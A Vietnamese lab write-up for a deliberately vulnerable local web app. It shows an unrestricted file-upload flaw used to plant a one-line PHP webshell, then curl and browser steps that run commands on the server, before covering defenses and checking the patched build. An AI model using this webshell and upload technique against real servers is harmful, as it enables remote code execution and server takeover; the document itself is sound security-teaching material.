# Kịch bản 6. Tải tệp không giới hạn → chiếm máy chủ (RCE)

Tài liệu này trình bày riêng kịch bản, quy trình kiểm chứng, kết quả và biện pháp phòng thủ. Quy ước môi trường chung nằm trong [hướng dẫn kịch bản Web](../README.md).

## Lý thuyết

Chức năng tải tệp không kiểm tra kiểu nội dung thực tế, giữ nguyên tên và phần mở rộng do người dùng cung cấp, rồi lưu tệp vào thư mục nằm **trong webroot**. Khi đó một tệp mã nguồn (ví dụ `.php`) tải lên sẽ được máy chủ web thực thi lúc truy cập trực tiếp. Kẻ tấn công tải lên một *webshell* và chạy lệnh hệ điều hành tùy ý — toàn quyền trên tiến trình máy chủ web (thực thi mã từ xa, RCE).

## Kỹ thuật và công cụ sử dụng

Tải lên một tệp PHP chứa webshell rồi gọi trực tiếp qua URL để thực thi lệnh.

**Dữ liệu thử:** Một tệp `shell.php` với nội dung tối giản `<?php system($_GET['cmd']); ?>`.

**Công cụ và giao diện:** Biểu mẫu tải tệp tại `/files`; trình duyệt hoặc `curl`; (tùy chọn) Burp Suite để sửa tên/kiểu tệp trong yêu cầu multipart.

**Mã nguồn liên quan:** [`app/src/Controllers/FileController.php`](../../../../app/src/Controllers/FileController.php), [`app/views/files.php`](../../../../app/views/files.php), [`docker/php/entrypoint.sh`](../../../../docker/php/entrypoint.sh).

## Môi trường và dữ liệu thử

Đăng nhập một tài khoản bất kỳ (ví dụ `admin`) tại `http://localhost:8080`. Mọi tài khoản đã đăng nhập đều dùng được chức năng tải tệp — không cần quyền quản trị.

Ở cấu hình có lỗi, tệp được lưu vào `app/public/uploads/` (trong webroot) và giữ nguyên tên gốc. Ở cấu hình đã vá, tệp được đổi tên ngẫu nhiên và lưu vào `app/storage/uploads/` (ngoài webroot), chỉ phục vụ qua trình tải xuống.

## Cách thực hiện

### Trình duyệt

1. Đăng nhập, mở trang **Tệp và tài liệu** (`/files`).
2. Tạo tệp `shell.php` với nội dung `<?php system($_GET['cmd']); ?>` rồi tải lên.
3. Trong danh sách tệp, bấm **Mở trực tiếp** — địa chỉ có dạng `/uploads/shell.php`.
4. Thêm tham số lệnh vào URL, ví dụ `/uploads/shell.php?cmd=id`, và quan sát kết quả lệnh chạy trên máy chủ.

### Dòng lệnh curl

```bash
BASE=http://localhost:8080
JAR=$(mktemp)
# Đăng nhập (cấu hình có lỗi không yêu cầu mã CSRF)
curl -sS -c "$JAR" --data "username=admin&password=Admin@Lab#2026" -o /dev/null "$BASE/login"
# Tải webshell lên
printf '<?php system($_GET["cmd"]); ?>' > shell.php
curl -sS -b "$JAR" -F "file=@shell.php;filename=shell.php" -F "is_public=1" \
  -o /dev/null -w '%{http_code}\n' "$BASE/files/upload"
# Thực thi lệnh từ xa
curl -sS "$BASE/uploads/shell.php?cmd=id"
curl -sS "$BASE/uploads/shell.php?cmd=whoami"
```

## Kết quả trên cấu hình có lỗi

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
```

Lệnh chạy trên máy chủ với quyền của tiến trình web (`www-data`). Từ đây có thể đọc tệp hệ thống, kết nối cơ sở dữ liệu, hoặc leo thang tiếp — tức máy chủ ứng dụng đã bị chiếm.

## Biện pháp phòng thủ

- Kiểm tra **kiểu MIME thực tế** của tệp (dùng `finfo`) theo danh sách trắng hẹp, không tin phần mở rộng hay `Content-Type` do người dùng gửi.
- **Đổi tên** tệp bằng chuỗi ngẫu nhiên và gán đuôi an toàn theo kiểu đã duyệt.
- Lưu tệp **ngoài webroot**, chỉ phục vụ gián tiếp qua trình tải xuống có kiểm soát (`Content-Disposition: attachment`, `X-Content-Type-Options: nosniff`).
- Giới hạn kích thước; tắt thực thi mã trong thư mục tải lên.

## Kết quả trên cấu hình đã vá

```bash
curl -sS -b "$JAR" -F "file=@shell.php;filename=shell.php" -F "_csrf=$CSRF" \
  -o /dev/null -w '%{http_code}\n' "$BASE/files/upload"
curl -sS -o /dev/null -w '%{http_code}\n' "$BASE/uploads/shell.php?cmd=id"
```

Kết quả:

```text
302        # tệp .php bị từ chối: "Định dạng tệp không được phép"
404        # không có tệp nào trong webroot để thực thi
```

Tệp `.php` bị từ chối vì kiểu MIME không nằm trong danh sách trắng. Tệp hợp lệ (txt/png/jpeg/pdf) vẫn tải lên được nhưng lưu ngoài webroot, đổi tên ngẫu nhiên và chỉ tải xuống qua `/download` — không thể thực thi.

## Dọn dữ liệu sau kiểm thử

Chạy `scripts/reset-data.sh` (hoặc `reset-data.ps1`): script xóa sạch `app/public/uploads/` và nạp lại dữ liệu mẫu.

## Ảnh minh chứng

**Upload: tải webshell lên trang Tệp.**

![Tải webshell](evidence/34-upload-shell.png)

**Upload: thực thi lệnh từ xa trên bản có lỗi.**

![RCE qua webshell](evidence/35-upload-rce.png)

**Upload: tệp .php bị từ chối trên bản đã vá.**

![Upload đã vá](evidence/36-upload-da-va.png)
